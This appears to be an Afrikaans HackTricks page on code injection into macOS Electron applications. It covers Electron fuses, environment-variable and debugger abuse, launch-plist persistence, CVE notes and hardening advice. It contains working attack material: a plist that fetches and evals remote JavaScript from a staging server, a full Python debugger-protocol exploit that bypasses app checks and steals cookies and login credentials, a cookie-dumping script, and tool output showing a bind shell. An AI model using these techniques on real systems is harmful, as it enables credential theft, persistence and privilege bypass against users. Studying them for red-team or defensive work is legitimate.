# macOS Electron-toepassings Injection

{{#include ../../../banners/hacktricks-training.md}}

## Basiese inligting

As jy nie weet wat Electron is nie, kan jy [**hier baie inligting vind**](https://book.hacktricks.wiki/en/desktop-application-security/electron-desktop-apps/index.html#rce-xss--contextisolation). Maar weet vir eers net dat Electron **node** uitvoer.\
En node het sekere **parameters** en **omgewingsveranderlikes** wat gebruik kan word om dit **ander kode te laat uitvoer**, benewens die aangeduide lêer.

Sien [Electron local code injection and snapshot tampering](../../../desktop-application-security/electron-desktop-apps/electron-local-code-injection-and-snapshot-tampering.md) vir die kruisplatform-voorvereiste van plaaslike skryftoegang en ASAR/V8-snapshotpaaie.

### Electron Fuses

Hierdie tegnieke word hierna bespreek, maar onlangs het Electron verskeie **sekuriteitsvlae bygevoeg om dit te voorkom**. Dit is die [**Electron Fuses**](https://www.electronjs.org/docs/latest/tutorial/fuses), en dit is dié wat gebruik word om te **voorkom** dat Electron-toepassings op macOS **willekeurige kode laai**:<sup>[[1]](#references)</sup>

- **`RunAsNode`**: Indien dit gedeaktiveer is, voorkom dit dat die omgewingsveranderlike **`ELECTRON_RUN_AS_NODE`** gebruik word om kode in te spuit.
- **`EnableNodeCliInspectArguments`**: Indien dit gedeaktiveer is, word parameters soos `--inspect` en `--inspect-brk` nie in ag geneem nie. Dit voorkom dat kode op hierdie manier ingespuit word.
- **`EnableEmbeddedAsarIntegrityValidation`**: Indien dit geaktiveer is, word die gelaaide **`asar`**-**lêer** deur macOS **gevalideer**. Dit **voorkom** dus **kode-inspuiting** deur die inhoud van hierdie lêer te wysig.
- **`OnlyLoadAppFromAsar`**: Indien dit geaktiveer is, sal daar nie in die volgende volgorde gesoek word om te laai nie: **`app.asar`**, **`app`** en laastens **`default_app.asar`**. Dit sal slegs `app.asar` nagaan en gebruik, wat verseker dat dit, **wanneer dit gekombineer** word met die **`embeddedAsarIntegrityValidation`**-fuse, **onmoontlik** is om **ongevalideerde kode te laai**.
- **`LoadBrowserProcessSpecificV8Snapshot`**: Indien dit geaktiveer is, gebruik die blaaierproses die lêer genaamd `browser_v8_context_snapshot.bin` vir sy V8-snapshot.

Nog ’n interessante fuse wat nie kode-inspuiting sal voorkom nie, is:

- **EnableCookieEncryption**: Indien dit geaktiveer is, word die koekiestoor op skyf met kriptografiese sleutels op bedryfstelselvlak geënkripteer.

### Kontroleer Electron Fuses

Jy kan hierdie **vlae** vanaf ’n toepassing **nagaan** met:

```bash
npx @electron/fuses read --app /Applications/Slack.app

Analyzing app: Slack.app
Fuse Version: v1
  RunAsNode is Disabled
  EnableCookieEncryption is Enabled
  EnableNodeOptionsEnvironmentVariable is Disabled
  EnableNodeCliInspectArguments is Disabled
  EnableEmbeddedAsarIntegrityValidation is Enabled
  OnlyLoadAppFromAsar is Enabled
  LoadBrowserProcessSpecificV8Snapshot is Disabled
```

### Modifying Electron Fuses

Soos die [**dokumentasie noem**](https://www.electronjs.org/docs/latest/tutorial/fuses#runasnode), word die **Electron Fuses**-konfigurasie binne die **Electron binary** ingestel, wat êrens die string **`dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX`** bevat.<sup>[[1]](#references)</sup>

In macOS-toepassings is dit tipies in `application.app/Contents/Frameworks/Electron Framework.framework/Electron Framework`

```bash
grep -R "dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX" Slack.app/
Binary file Slack.app//Contents/Frameworks/Electron Framework.framework/Versions/A/Electron Framework matches
```

Jy kan hierdie lêer in [https://hexed.it/](https://hexed.it/) laai en na die vorige string soek. Ná hierdie string kan jy in ASCII die syfer "0" of "1" sien, wat aandui of elke fuse gedeaktiveer of geaktiveer is. Verander net die heksadesimale kode (`0x30` is `0` en `0x31` is `1`) om **die fuse-waardes te verander**.

<figure><img src="../../../images/image (34).png" alt=""><figcaption></figcaption></figure>

Let daarop dat die app nie sal loop as jy probeer om die **`Electron Framework`-binary** binne 'n app met hierdie gewysigde bytes te **oorskryf** nie.

## RCE deur kode by Electron Applications te voeg

Daar kan **eksterne JS/HTML-lêers** wees wat 'n Electron App gebruik. 'n Aanvaller kan dus kode in hierdie lêers inspuit, waarvan die handtekening nie nagegaan sal word nie, en arbitrêre kode in die konteks van die app uitvoer.

> [!CAUTION]
> Daar is egter tans 2 beperkings:
>
> - Die **`kTCCServiceSystemPolicyAppBundles`**-toestemming is **nodig** om 'n App te wysig, so dit is by verstek nie meer moontlik nie.
> - Die saamgestelde **`asap`**-lêer het gewoonlik die fuses **`embeddedAsarIntegrityValidation`** `and` **`onlyLoadAppFromAsar`** **geaktiveer**
>
> Dit maak hierdie aanvalspad ingewikkelder (of onmoontlik).

Let daarop dat dit moontlik is om die vereiste van **`kTCCServiceSystemPolicyAppBundles`** te omseil deur die toepassing na 'n ander gids (soos **`/tmp`**) te kopieer, die vouer **`app.app/Contents`** na **`app.app/NotCon`** te hernoem, die **asar**-lêer met jou **kwaadwillige** kode te **wysig**, dit na **`app.app/Contents`** terug te hernoem en dit uit te voer.<sup>[[5]](#references)</sup>

Jy kan die kode uit die asar-lêer uitpak met:

```bash
npx asar extract app.asar app-decomp
```

En pak dit weer in nadat jy dit gewysig het met:

```bash
npx asar pack app-decomp app-new.asar
```

## RCE met ELECTRON_RUN_AS_NODE

Volgens [**die dokumentasie**](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node), as hierdie omgewingsveranderlike gestel is, sal dit die proses as ’n normale Node.js-proses begin.<sup>[[6]](#references)</sup>

```bash
# Run this
ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
# Then from the nodeJS console execute:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

> [!CAUTION]
> As die fuse **`RunAsNode`** gedeaktiveer is, sal die omgewingsveranderlike **`ELECTRON_RUN_AS_NODE`** geïgnoreer word, en dit sal nie werk nie.

### Injection vanaf die App Plist

Soos [**hier voorgestel**](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks/), kan jy hierdie omgewingsveranderlike in 'n plist misbruik om persistence te handhaaf:<sup>[[2]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
    </dict>
    <key>Label</key>
    <string>com.xpnsec.hideme</string>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>-e</string>
        <string>const { spawn } = require("child_process"); spawn("osascript", ["-l","JavaScript","-e","eval(ObjC.unwrap($.NSString.alloc.initWithDataEncoding( $.NSData.dataWithContentsOfURL( $.NSURL.URLWithString('http://stagingserver/apfell.js')), $.NSUTF8StringEncoding)));"]);</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
</dict>
</plist>
```

## RCE with `NODE_OPTIONS`

Jy kan die payload in ’n ander lêer stoor en dit uitvoer:

```bash
# Content of /tmp/payload.js
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator');

# Execute
NODE_OPTIONS="--require /tmp/payload.js" ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
```

> [!CAUTION]
> As die fuse **`EnableNodeOptionsEnvironmentVariable`** **gedeaktiveer** is, sal die app die env var **NODE_OPTIONS** ignoreer wanneer dit geloods word, tensy die env variable **`ELECTRON_RUN_AS_NODE`** gestel is. Dit sal ook geïgnoreer word as die fuse **`RunAsNode`** gedeaktiveer is.
>
> As jy nie **`ELECTRON_RUN_AS_NODE`** stel nie, sal jy die **fout** kry: `Most NODE_OPTIONs are not supported in packaged apps. See documentation for more details.`

### Injection vanuit die App Plist

Jy kan hierdie env variable in ’n plist misbruik om persistence te behou deur hierdie sleutels by te voeg:

```xml
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
           <key>NODE_OPTIONS</key>
           <string>--require /tmp/payload.js</string>
    </dict>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## RCE met inspecting

Volgens [**hierdie**](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f), as jy ’n Electron-toepassing uitvoer met vlae soos **`--inspect`**, **`--inspect-brk`** en **`--remote-debugging-port`**, sal ’n **debug-poort oop wees** sodat jy daaraan kan koppel (byvoorbeeld vanaf Chrome by `chrome://inspect`) en **kode daarin kan inject** of selfs nuwe prosesse kan begin.<sup>[[7]](#references)</sup>\
Byvoorbeeld:

```bash
/Applications/Signal.app/Contents/MacOS/Signal --inspect=9229
# Connect to it using chrome://inspect and execute a calculator with:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

In [**hierdie blogplasing**](https://hackerone.com/reports/1274695) word hierdie debugging misbruik om ’n headless Chrome te laat **willekeurige lêers op willekeurige plekke aflaai**.<sup>[[8]](#references)</sup>

> [!TIP]
> As ’n app sy eie manier het om te kontroleer of env variables of params soos `--inspect` gestel is, kan jy probeer om dit tydens runtime te **omseil** met die arg `--inspect-brk`, wat **die uitvoering** aan die begin van die app sal **stop** en ’n omseiling uitvoer (byvoorbeeld deur die args of env variables van die huidige proses te oorskryf).

Die volgende was ’n exploit: deur die app met die param `--inspect-brk` te monitor en uit te voer, was dit moontlik om die pasgemaakte beskerming te omseil (deur die params van die proses te oorskryf om `--inspect-brk` te verwyder) en daarna ’n JS-payload in te spuit om cookies en credentials uit die app te dump:

```python
import asyncio
import websockets
import json
import requests
import os
import psutil
from time import sleep

INSPECT_URL = None
CONT = 0
CONTEXT_ID = None
NAME = None
UNIQUE_ID = None

JS_PAYLOADS = """
var { webContents } = require('electron');
var fs = require('fs');

var wc = webContents.getAllWebContents()[0]


function writeToFile(filePath, content) {
    const data = typeof content === 'string' ? content : JSON.stringify(content, null, 2);

    fs.writeFile(filePath, data, (err) => {
        if (err) {
            console.error(`Error writing to file ${filePath}:`, err);
        } else {
            console.log(`File written successfully at ${filePath}`);
        }
    });
}

function get_cookies() {
    intervalIdCookies = setInterval(() => {
        console.log("Checking cookies...");
        wc.session.cookies.get({})
        .then((cookies) => {
            tokenCookie = cookies.find(cookie => cookie.name === "token");
            if (tokenCookie){
                writeToFile("/tmp/cookies.txt", cookies);
                clearInterval(intervalIdCookies);
                wc.executeJavaScript(`alert("Cookies stolen and written to /tmp/cookies.txt")`);
            }
        })
    }, 1000);
}

function get_creds() {
    in_location = false;
    intervalIdCreds = setInterval(() => {
        if (wc.mainFrame.url.includes("https://www.victim.com/account/login")) {
            in_location = true;
            console.log("Injecting creds logger...");
            wc.executeJavaScript(`
                (function() {
                    email = document.getElementById('login_email_id');
                    password = document.getElementById('login_password_id');
                    if (password && email) {
                        return email.value+":"+password.value;
                    }
                })();
            `).then(result => {
                writeToFile("/tmp/victim_credentials.txt", result);
            })
        }
        else if (in_location) {
            wc.executeJavaScript(`alert("Creds stolen and written to /tmp/victim_credentials.txt")`);
            clearInterval(intervalIdCreds);
        }
    }, 10); // Check every 10ms
    setTimeout(() => clearInterval(intervalId), 20000); // Stop after 20 seconds
}

get_cookies();
get_creds();
console.log("Payloads injected");
"""

async def get_debugger_url():
    """
    Fetch the local inspector's WebSocket URL from the JSON endpoint.
    Assumes there's exactly one debug target. 
    """
    global INSPECT_URL

    url = "http://127.0.0.1:9229/json"
    response = requests.get(url)
    data = response.json()
    if not data:
        raise RuntimeError("No debug targets found on port 9229.")
    # data[0] should contain an object with "webSocketDebuggerUrl"
    ws_url = data[0].get("webSocketDebuggerUrl")
    if not ws_url:
        raise RuntimeError("webSocketDebuggerUrl not found in inspector data.")
    INSPECT_URL = ws_url


async def monitor_victim():
    print("Monitoring victim process...")
    found = False
    while not found:
        sleep(1)  # Check every second
        for process in psutil.process_iter(attrs=['pid', 'name']):
            try:
                # Check if the process name contains "victim"
                if process.info['name'] and 'victim' in process.info['name']:
                    found = True
                    print(f"Found victim process (PID: {process.info['pid']}). Terminating...")
                    os.kill(process.info['pid'], 9)  # Force kill the process
            except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
                # Handle processes that might have terminated or are inaccessible
                pass
    os.system("open /Applications/victim.app --args --inspect-brk")

async def bypass_protections():
    global CONTEXT_ID, NAME, UNIQUE_ID
    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        
        sleep(1)

        await send_cmd(ws, "Debugger.enable", {"maxScriptsCacheSize": 10000000})

        await send_cmd(ws, "Profiler.enable")

        await send_cmd(ws, "Debugger.setBlackboxPatterns", {"patterns": ["/node_modules/|/browser_components/"], "skipAnonnymous": False})

        await send_cmd(ws, "Runtime.runIfWaitingForDebugger")

        await send_cmd(ws, "Runtime.executionContextCreated", get_first=False, params={"context": {"id": CONTEXT_ID, "origin": "", "name": NAME, "uniqueId": UNIQUE_ID, "auxData": {"isDefault": True}}})

        code_to_inject = """process['argv'] = ['/Applications/victim.app/Contents/MacOS/victim']"""
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression": code_to_inject, "uniqueContextId":UNIQUE_ID})
        print("Injected code to bypass protections")


async def js_payloads():
    global CONT, CONTEXT_ID, NAME, UNIQUE_ID

    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        await send_cmd(ws, "Runtime.compileScript", get_first=False, params={"expression":JS_PAYLOADS,"sourceURL":"","persistScript":False,"executionContextId":1})
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression":JS_PAYLOADS,"objectGroup":"console","includeCommandLineAPI":True,"silent":False,"returnByValue":False,"generatePreview":True,"userGesture":False,"awaitPromise":False,"replMode":True,"allowUnsafeEvalBlockedByCSP":True,"uniqueContextId":UNIQUE_ID})



async def main():
    await monitor_victim()
    sleep(3)
    await get_debugger_url()
    await bypass_protections()

    sleep(7)

    await js_payloads()
    


async def send_cmd(ws, method, get_first=False, params={}):
    """
    Send a command to the inspector and read until we get a response with matching "id".
    """
    global CONT

    CONT += 1

    # Send the command
    await ws.send(json.dumps({"id": CONT, "method": method, "params": params}))
    sleep(0.4)

    # Read messages until we get our command result
    while True:
        response = await ws.recv()
        data = json.loads(response)

        # Print for debugging
        print(f"[{method} / {CONT}] ->", data)

        if get_first:
            return data

        # If this message is a response to our command (by matching "id"), break
        if data.get("id") == CONT:
            return data

        # Otherwise it's an event or unrelated message; keep reading

if __name__ == "__main__":
    asyncio.run(main())
```

> [!CAUTION]
> As die fuse **`EnableNodeCliInspectArguments`** gedeaktiveer is, sal die app **node-parameters ignoreer** (soos `--inspect`) wanneer dit geloods word, tensy die omgewingsveranderlike **`ELECTRON_RUN_AS_NODE`** ingestel is. Dit sal ook **geïgnoreer** word as die fuse **`RunAsNode`** gedeaktiveer is.
>
> Jy kan egter steeds die **Electron-parameter `--remote-debugging-port=9229`** gebruik, maar die vorige payload sal nie werk om ander prosesse uit te voer nie.

Deur die parameter **`--remote-debugging-port=9222`** te gebruik, is dit moontlik om inligting uit die Electron-app te steel, soos die **geskiedenis** (met GET-opdragte) of die browser se **cookies** (hulle word **gedekripteer** binne die browser, en daar is ’n **JSON-endpoint** wat dit teruggee).

Jy kan leer hoe om dit te doen [**hier**](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e) en [**hier**](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f), en die outomatiese tool [WhiteChocolateMacademiaNut](https://github.com/slyd0g/WhiteChocolateMacademiaNut) of ’n eenvoudige script soos hierdie gebruik:<sup>[[9]](#references)[[10]](#references)</sup>

```python
import websocket
ws = websocket.WebSocket()
ws.connect("ws://localhost:9222/devtools/page/85976D59050BFEFDBA48204E3D865D00", suppress_origin=True)
ws.send('{\"id\": 1, \"method\": \"Network.getAllCookies\"}')
print(ws.recv()
```



### Injection vanaf die App Plist

Jy kan hierdie omgewingsveranderlike in ’n plist misbruik om persistensie te behou deur hierdie sleutels by te voeg:

```xml
<dict>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>--inspect</string>
    </array>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## TCC-omseiling deur ouer weergawes te misbruik

> [!TIP]
> Die TCC-daemon van macOS kontroleer nie die uitgevoerde weergawe van die toepassing nie. As jy dus **nie met enige van die vorige tegnieke kode in ’n Electron-toepassing kan inject nie**, kan jy ’n vorige weergawe van die APP aflaai en kode daarin inject, aangesien dit steeds die TCC-privileges sal hê (tensy Trust Cache dit voorkom).

## Voer nie-JS-kode uit

Met die vorige tegnieke kan jy **JS-kode binne die proses van die Electron-toepassing uitvoer**. Onthou egter dat die **child processes onder dieselfde sandbox-profiel as die ouertoepassing loop en hul TCC-permissies erf**.\
As jy dus entitlements wil misbruik om byvoorbeeld toegang tot die kamera of mikrofoon te kry, kan jy eenvoudig **’n ander binary vanuit die proses uitvoer**.

## Noemenswaardige Electron macOS-kwesbaarhede (2023-2024)

### CVE-2023-44402 – ASAR-integriteitsomseiling

Electron ≤22.3.23 en verskeie 23-27-voorvrystellings het ’n aanvaller met skryftoegang tot die `.app/Contents/Resources`-lêergids toegelaat om die `embeddedAsarIntegrityValidation` **en** `onlyLoadAppFromAsar`-fuses te omseil. Die fout was ’n *lêertipeverwarring* in die integriteitskontroleerder wat toegelaat het dat ’n vervaardigde **lêergids genaamd `app.asar`** in plaas van die gevalideerde argief gelaai word. Gevolglik is enige JavaScript in daardie lêergids uitgevoer wanneer die toepassing begin het. Selfs verskaffers wat die hardening-riglyne gevolg en albei fuses geaktiveer het, was dus steeds kwesbaar op macOS.<sup>[[3]](#references)</sup>

Reggestelde Electron-weergawes: **22.3.24**, **24.8.3**, **25.8.1**, **26.2.1** en **27.0.0-alpha.7**. Aanvallers wat ’n toepassing vind wat ’n ouer build gebruik, kan `Contents/Resources/app.asar` met hul eie lêergids oorskryf om kode met die toepassing se TCC-entitlements uit te voer.<sup>[[3]](#references)</sup> 

### 2024-“RunAsNode” / “enableNodeCliInspectArguments”-CVE-groepering

In Januarie 2024 het ’n reeks CVE’s (CVE-2024-23738 tot CVE-2024-23743) aan die lig gebring dat baie Electron-toepassings met die **RunAsNode**- en **EnableNodeCliInspectArguments**-fuses steeds geaktiveer word. ’n Plaaslike aanvaller kan die program dus herbegin met die omgewingsveranderlike `ELECTRON_RUN_AS_NODE=1` of vlae soos `--inspect-brk` om dit in ’n *generiese* Node.js-proses te verander en al die toepassing se sandbox- en TCC-permissies te erf.<sup>[[4]](#references)</sup>

Hoewel die Electron-span die “kritieke” gradering betwis het en opgemerk het dat ’n aanvaller reeds plaaslike kode-uitvoering nodig het, is die kwessie steeds waardevol tydens post-exploitation omdat dit enige kwesbare Electron-bundel omskep in ’n *living-off-the-land*-binary wat byvoorbeeld Contacts, Photos of ander sensitiewe hulpbronne kan lees waartoe die rekenaartoepassing voorheen toegang gekry het.<sup>[[4]](#references)</sup>

Verdedigingsriglyne van die Electron-onderhouers:<sup>[[4]](#references)</sup>

* Deaktiveer die `RunAsNode`- en `EnableNodeCliInspectArguments`-fuses in production-builds.
* Gebruik die nuwer **UtilityProcess**-API as jou toepassing wettiglik ’n helper-Node.js-proses benodig, eerder as om daardie fuses weer te aktiveer. 

## Outomatiese injection

- [**electroniz3r**](https://github.com/r3ggi/electroniz3r)

Die instrument [**electroniz3r**](https://github.com/r3ggi/electroniz3r) kan maklik gebruik word om **kwesbare Electron-toepassings** te vind wat geïnstalleer is, en kode daarin te inject. Hierdie instrument sal probeer om die **`--inspect`**-tegniek te gebruik:<sup>[[5]](#references)</sup>

Jy moet dit self compileer en kan dit soos volg gebruik:

```bash
# Find electron apps
./electroniz3r list-apps

╔══════════════════════════════════════════════════════════════════════════════════════════════════════╗
║    Bundle identifier                      │       Path                                               ║
╚──────────────────────────────────────────────────────────────────────────────────────────────────────╝
com.microsoft.VSCode                         /Applications/Visual Studio Code.app
org.whispersystems.signal-desktop            /Applications/Signal.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.neo4j.neo4j-desktop                      /Applications/Neo4j Desktop.app
com.electron.dockerdesktop                   /Applications/Docker.app/Contents/MacOS/Docker Desktop.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.github.GitHubClient                      /Applications/GitHub Desktop.app
com.ledger.live                              /Applications/Ledger Live.app
com.postmanlabs.mac                          /Applications/Postman.app
com.tinyspeck.slackmacgap                    /Applications/Slack.app
com.hnc.Discord                              /Applications/Discord.app

# Check if an app has vulenrable fuses vulenrable
## It will check it by launching the app with the param "--inspect" and checking if the port opens
/electroniz3r verify "/Applications/Discord.app"

/Applications/Discord.app started the debug WebSocket server
The application is vulnerable!
You can now kill the app using `kill -9 57739`

# Get a shell inside discord
## For more precompiled-scripts check the code
./electroniz3r inject "/Applications/Discord.app" --predefined-script bindShell

/Applications/Discord.app started the debug WebSocket server
The webSocketDebuggerUrl is: ws://127.0.0.1:13337/8e0410f0-00e8-4e0e-92e4-58984daf37e5
Shell binding requested. Check `nc 127.0.0.1 12345`
```

- [https://github.com/boku7/Loki](https://github.com/boku7/Loki)

Loki is ontwerp om Electron-toepassings te backdoor deur die toepassings se JavaScript-lêers met Loki se Command & Control JavaScript-lêers te vervang.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Electron Fuses](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [2] [macOS-inspuiting via derdeparty-raamwerke - TrustedSec](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks)
- [3] [ASAR-integriteitsomseiling via lêertipeverwarring (GHSA-7m48-wc93-9g85)](https://github.com/electron/electron/security/advisories/GHSA-7m48-wc93-9g85)
- [4] [Verklaring oor 'runAsNode'-CVE's - Electron](https://www.electronjs.org/blog/statement-run-as-node-cves)
- [5] [DEF CON 31 - macOS-privaatheid ELECTRONiseer - ’n Nuwe wapen in jou Red Teaming-wapenrusting - Wojciech Reguła](https://m.youtube.com/watch?v=VWQY5R2A6X8)
- [6] [Omgewingsveranderlikes | Electron](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node)
- [7] [Waarom Electron-toepassings nie jou geheime vertroulik kan stoor nie: --inspect-opsie](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f)
- [8] [HackerOne-verslag #1274695 - Electron-ontfouting misbruik om arbitrêre lêers af te laai](https://hackerone.com/reports/1274695)
- [9] [Hande in die koekiepot: Koekies aflaai met Chromium se Remote Debugger-poort - SpecterOps](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e)
- [10] [Ontfouting van foute met die aflaai van koekies met Chromium se Remote Debugger - slyd0g](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f)

{{#include ../../../banners/hacktricks-training.md}}
